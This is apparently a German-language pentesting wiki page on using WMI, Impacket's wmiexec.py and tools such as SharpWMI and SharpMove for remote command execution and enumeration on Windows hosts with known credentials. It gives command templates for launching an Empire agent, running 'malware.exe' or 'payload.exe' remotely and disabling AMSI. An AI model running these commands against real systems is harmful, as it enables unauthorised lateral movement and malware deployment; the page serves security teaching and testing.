# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>So funktioniert es – erklärt

Auf Hosts, für die der Benutzername und entweder das Passwort oder der Hash bekannt sind, können mithilfe von WMI Prozesse gestartet werden. Wmiexec führt Befehle über WMI aus und bietet damit eine halbinteraktive Shell.

**dcomexec.py:** Dieses Skript nutzt verschiedene DCOM-Endpunkte und bietet eine halbinteraktive Shell ähnlich wie `wmiexec.py`. Der ausgewählte Wert `-object` bestimmt den Endpunkt. Zu den unterstützten Objekten gehören `MMC20.Application`, `ShellWindows` und `ShellBrowserWindow`, wobei Letzteres die im ursprünglichen Walkthrough hervorgehobene Shell-Browser-Window-Technik bereitstellt.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Abruf von Impacket-WMI-Ausgaben

`wmiexec.py` ruft `Win32_Process.Create` über DCOM/WMI mit dem angegebenen Administratorkonto auf. Standardmäßig leitet es stdout und stderr in eine temporäre Datei um, deren Name mit `__` beginnt, gefolgt von einem Zeitstempel, und die sich auf der Freigabe `ADMIN$` des Zielsystems befindet. Die Datei wird über SMB ausgelesen und anschließend gelöscht. Zum Abrufen der Ausgabe sind daher DCOM-Zugriff sowie eine Freigabe erforderlich, in die der Remoteprozess schreiben kann und die über SMB lesbar ist. Mit der Option `-share` wird eine andere Ausgabefreigabe ausgewählt; `-nooutput` führt den Befehl aus, ohne eine SMB-Verbindung herzustellen oder die Ausgabe abzurufen.<sup>[[4]](#references)</sup>

Eine beobachtete Datei `__` in `ADMIN$` kann daher ein kurzlebiges Artefakt mit einem Befehlsergebnis sein und muss keine bereitgestellte ausführbare Datei darstellen.<sup>[[4]](#references)[[5]](#references)</sup> Der berichtete Fall verwendete separat [Windows-Registrierungswerte für Bereitstellung und Rückgabe](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) für Befehle, die über DCOM/CIM ausgeführt wurden; das ist nicht der standardmäßige SMB-Ausgabepfad von `wmiexec.py`.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>WMI-Grundlagen

### Namespace

WMI ist hierarchisch wie ein Verzeichnis aufgebaut. Der Container der obersten Ebene ist \root; darunter sind weitere Verzeichnisse, sogenannte Namespaces, angeordnet.<sup>[[1]](#references)</sup>
Befehle zum Auflisten der Namespaces:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Klassen innerhalb eines Namespace lassen sich wie folgt auflisten:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Klassen**

Für alle WMI-Operationen ist es entscheidend, den Namen einer WMI-Klasse, etwa win32_process, und den Namespace zu kennen, in dem sie sich befindet.
Befehle zum Auflisten der Klassen, deren Name mit `win32` beginnt:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Aufruf einer Klasse:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Methoden

Methoden sind eine oder mehrere ausführbare Funktionen von WMI-Klassen und können ausgeführt werden.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMI-Aufzählung

### <span class="translation-source-anchor" id="wmi-service-status"></span>Status des WMI-Dienstes

Befehle zur Überprüfung, ob der WMI-Dienst betriebsbereit ist:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>System- und Prozessinformationen

Erfassen von System- und Prozessinformationen über WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Für Angreifer ist WMI ein leistungsstarkes Werkzeug, um sensible Daten über Systeme oder Domänen aufzulisten.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Mit sorgfältig zusammengestellten Befehlen lassen sich per Fernzugriff gezielt Informationen über WMI abfragen, etwa zu lokalen Administratoren oder angemeldeten Benutzern.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Manuelle WMI-Abfragen per Fernzugriff**

Durch gezielte WMI-Abfragen lassen sich lokale Administratoren auf einem Remotecomputer und angemeldete Benutzer unauffällig identifizieren. `wmic` kann außerdem Befehle aus einer Textdatei lesen und so gleichzeitig auf mehreren Knoten ausführen.<sup>[[1]](#references)</sup>

Um einen Prozess per WMI remote auszuführen, beispielsweise um einen Empire-Agenten bereitzustellen, wird die folgende Befehlsstruktur verwendet. Eine erfolgreiche Ausführung wird durch den Rückgabewert „0“ angezeigt:<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Dieser Prozess veranschaulicht die Möglichkeiten von WMI zur Remoteausführung und Systemaufzählung und hebt den Nutzen sowohl für die Systemadministration als auch für Penetrationstests hervor.

## <span class="translation-source-anchor" id="automatic-tools"></span>Automatische Tools

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Sie könnten auch **`wmiexec` von Impacket** verwenden.


## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Mit Anmeldedaten Windows-Rechner übernehmen – Teil 3 (WMI und WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Einsteigerhandbuch zum Impacket-Toolkit, Teil 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM trifft europäische Schulen](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
